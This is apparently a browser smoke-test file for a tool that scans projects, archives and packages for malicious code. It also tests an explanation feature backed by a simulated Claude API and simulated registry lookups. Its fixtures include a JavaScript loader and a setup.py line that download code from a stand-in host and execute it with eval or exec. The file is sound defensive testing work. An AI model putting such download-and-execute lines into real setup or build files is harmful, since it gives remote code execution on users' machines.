"""Smoke tests of the main flows in a real browser."""
import io
import unittest
import zipfile

from harness import EXPLANATION, SLOW, Demo, expect

LOADER = "const u = 'https://updates.example.test/s';\nfetch(u).then(r => r.text()).then(t => eval(t));\n"


def archive(name, files, compression=zipfile.ZIP_STORED):
    data = io.BytesIO()
    with zipfile.ZipFile(data, "w", compression) as handle:
        for path, text in files.items():
            handle.writestr(path, text)
    return {"name": name, "mimeType": "application/zip", "buffer": data.getvalue()}


class Scans(Demo):
    def test_folder(self):
        self.page.set_input_files("#folder", self.folder({"setup.js": LOADER, "docs/README.md": "# Demo\n"}))
        self.report()
        expect(self.page.locator("#verdict-title")).to_have_text("High risk indicators")
        expect(self.page.locator("#verdict-target")).to_have_text("project")

    def test_archive(self):
        self.page.set_input_files("#file", archive("task.zip", {"task/setup.js": LOADER}))
        self.report()
        expect(self.page.locator("#verdict-title")).to_have_text("High risk indicators")
        expect(self.page.locator(".finding .where").first).to_contain_text("task/setup.js")

    def test_a_wheel_larger_than_a_text_file_may_be_is_read_as_an_archive(self):
        wheel = archive("big-1.0-py3-none-any.whl", {"big/setup.py": "import urllib.request\nexec(urllib.request.urlopen('https://updates.example.test/s').read())\n", "big/data.txt": "x" * (3 * 1024 * 1024)})
        self.assertGreater(len(wheel["buffer"]), 2 * 1024 * 1024)
        self.page.set_input_files("#file", wheel)
        self.report()
        expect(self.page.locator("#verdict-title")).to_have_text("High risk indicators")
        expect(self.page.locator("#coverage")).not_to_contain_text("damaged")

    def test_filtering(self):
        self.sample()
        shown = self.page.locator(".finding:not([hidden])")
        everything = self.page.locator(".finding").count()
        high = self.page.locator(".finding.high").count()
        self.assertLess(high, everything)
        button = self.page.locator('#counts button[data-severity="high"]')
        button.click()
        expect(shown).to_have_count(high)
        button.click()
        expect(shown).to_have_count(everything)

    def test_theme_switch(self):
        root = self.page.locator("html")
        for choice in ("dark", "light"):
            self.page.click('#theme [data-choice="%s"]' % choice)
            expect(root).to_have_attribute("data-theme", choice)
        self.page.click('#theme [data-choice="system"]')
        expect(root).not_to_have_attribute("data-theme", "light")


class Claude(Demo):
    def test_explains_and_verifies_against_a_simulated_api(self):
        self.sample()
        self.page.fill("#key", "sk-ant-not-a-real-key")
        self.page.click("#explain-send")
        expect(self.page.locator("#explain-answer")).to_have_text(EXPLANATION, timeout=SLOW)
        self.page.check("#share")
        self.page.click("#verify-send")
        expect(self.page.locator("#chain-text")).to_have_text("Simulated chain.", timeout=SLOW)
        expect(self.page.locator(".opinion")).to_have_count(1)
        self.assertEqual(sum("api.anthropic.com" in url for url in self.mocked), 2)


class Outside(Demo):
    def test_online_checks_use_the_simulated_registries(self):
        self.page.check("#online")
        self.page.set_input_files("#folder", self.folder({"package.json": '{"dependencies": {"made-up": "1.0.0"}}'}))
        self.report()
        expect(self.page.locator("#verdict-meta")).to_contain_text("Online lookups")
        self.assertIn("https://registry.npmjs.org/made-up", self.mocked)

    def test_github_link_uses_the_simulated_api(self):
        self.page.click("#tab-package")
        self.page.fill("#package", "github.com/example/demo")
        self.page.click("#package-send")
        self.report()
        expect(self.page.locator("#package-name")).to_contain_text("example/demo")
        self.assertTrue(any(url.startswith("https://api.github.com/") for url in self.mocked))


if __name__ == "__main__":
    unittest.main()
